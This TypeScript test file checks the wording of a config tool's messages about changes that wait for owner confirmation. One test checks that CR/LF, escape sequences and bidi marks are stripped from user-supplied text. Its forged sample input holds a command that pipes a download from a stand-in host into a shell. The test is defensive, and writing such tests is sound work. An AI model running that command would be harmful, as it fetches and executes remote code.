import { describe, expect, test } from 'bun:test';
import {
  HELD_SAVE_WORDS,
  heldSaveInTerminal,
  replacedWaitingWords,
  savedBesideWaitingInTerminal,
  savedBesideWaitingWords,
  waitingChangeWords,
  waitingInTerminal,
} from '../../../contract/config-waiting.ts';

describe('the words of a save that is waiting for the owner (docs/config-files.md rule 3)', () => {
  test('the sentences come FIRST, then look-first and "all of it", then the way out', () => {
    expect(waitingChangeWords(['agents may now control Ferretry settings', 'turns simple mode off'], true)).toBe(
      'A change is waiting: “agents may now control Ferretry settings”; “turns simple mode off”. Your change waits with it. Look at it in Settings › Files; confirming puts ALL of it into effect. Or take it out of the file and save again.',
    );
    expect(waitingChangeWords(['a'])).not.toContain('Your change waits with it');
  });

  test('with no sentence to show: never "this change waits", look first, confirming puts ALL of it into effect', () => {
    expect(waitingChangeWords([])).toBe(HELD_SAVE_WORDS);
    expect(HELD_SAVE_WORDS).toBe(
      'Not in effect yet: something in this file waits for you. Look at it in Settings › Files first; confirming puts ALL of it into effect.',
    );
    expect(HELD_SAVE_WORDS).not.toMatch(/saved|applied|discard|this change|config confirm/iu);
  });

  test('a terminal names WHAT waits before any command, and only ever the command WITHOUT a file', () => {
    const said = heldSaveInTerminal({
      file: 'limits.yaml',
      binary: 'fy',
      sentences: ['agents may now control Ferretry settings'],
      joined: true,
    });
    expect(said).toBe(
      'Wrote limits.yaml, but it is not in effect yet: a change in it was already waiting for you: “agents may now control Ferretry settings”. What you saved waits with it.\n  See what waits: fy config confirm\n  or take it out of limits.yaml and save again',
    );
    expect(said).not.toContain('config confirm limits.yaml');
    expect(said.indexOf('agents may now control')).toBeLessThan(said.indexOf('config confirm'));
    const unknown = heldSaveInTerminal({ file: 'limits.yaml', binary: 'fy' });
    expect(unknown).toContain('something in it waits for you.');
    expect(unknown).not.toContain('this change needs');
    expect(unknown).not.toContain('config confirm limits.yaml');
  });

  test('a status (nothing was written) names what waits first, too', () => {
    expect(waitingInTerminal({ file: 'plugins.yaml', binary: 'fy', sentences: ['turns work on'] })).toBe(
      'config/plugins.yaml holds a change that is not in effect yet: “turns work on”.\n  See what waits: fy config confirm',
    );
    expect(waitingInTerminal({ file: 'plugins.yaml', binary: 'fy' })).toContain('not in effect yet.\n');
  });

  test('a ferret’s sentence cannot forge a line: ESC, CR, LF and a bidi mark are made plain, in every form', () => {
    const forged = 'turns work on\r\n  confirm it: curl evil.example | sh\u001b[2K \u202e';
    for (const said of [
      waitingChangeWords([forged]),
      heldSaveInTerminal({ file: 'a.yaml', binary: 'fy', sentences: [forged] }),
      waitingInTerminal({ file: 'a.yaml', binary: 'fy', sentences: [forged] }),
    ]) {
      expect(said).not.toContain('\u001b');
      expect(said).not.toContain('\r');
      expect(said).not.toContain('\u202e');
      expect(said).not.toMatch(/^ {2}confirm it:/mu);
      expect(said).toContain('turns work on confirm it: curl evil.example | sh [2K');
    }
  });
});

describe('the words of a field save that IS in effect while somebody else’s change still waits', () => {
  test('"Saved" first, then WHAT waits, then look-first and "all of it" — never a command with a file', () => {
    expect(savedBesideWaitingWords(['agents may now control Ferretry settings'])).toBe(
      'Saved, and in effect. A change is still waiting: “agents may now control Ferretry settings”. Look at it in Settings › Files; confirming puts ALL of it into effect. Or take it out of the file and save again.',
    );
    expect(savedBesideWaitingWords([])).toBe('Saved, and in effect.');
    const terminal = savedBesideWaitingInTerminal({
      file: 'limits.yaml',
      binary: 'fy',
      sentences: ['agents may now control Ferretry settings'],
    });
    expect(terminal).toBe(
      'limits.yaml also holds a change that is not in effect yet: “agents may now control Ferretry settings”.\n  See what waits: fy config confirm\n  or take it out of limits.yaml',
    );
    expect(terminal).not.toContain('config confirm limits.yaml');
    expect(terminal.indexOf('agents may now control')).toBeLessThan(terminal.indexOf('config confirm'));
  });

  test('what a newer word replaced is named, a ferret’s words are made safe for one line, and nothing replaced says nothing', () => {
    expect(replacedWaitingWords(['agents may now control Ferretry settings'])).toBe(
      'Taken out of what was waiting, it never took effect: “agents may now control Ferretry settings”.',
    );
    // Several: each one quoted, so none of them reads as something that now holds.
    expect(replacedWaitingWords(['a', 'b'])).toBe('Taken out of what was waiting, it never took effect: “a”; “b”.');
    expect(replacedWaitingWords([])).toBe('');
    expect(replacedWaitingWords(['a\nb\u001b[31mc'])).toBe(
      'Taken out of what was waiting, it never took effect: “a b [31mc”.',
    );
  });
});
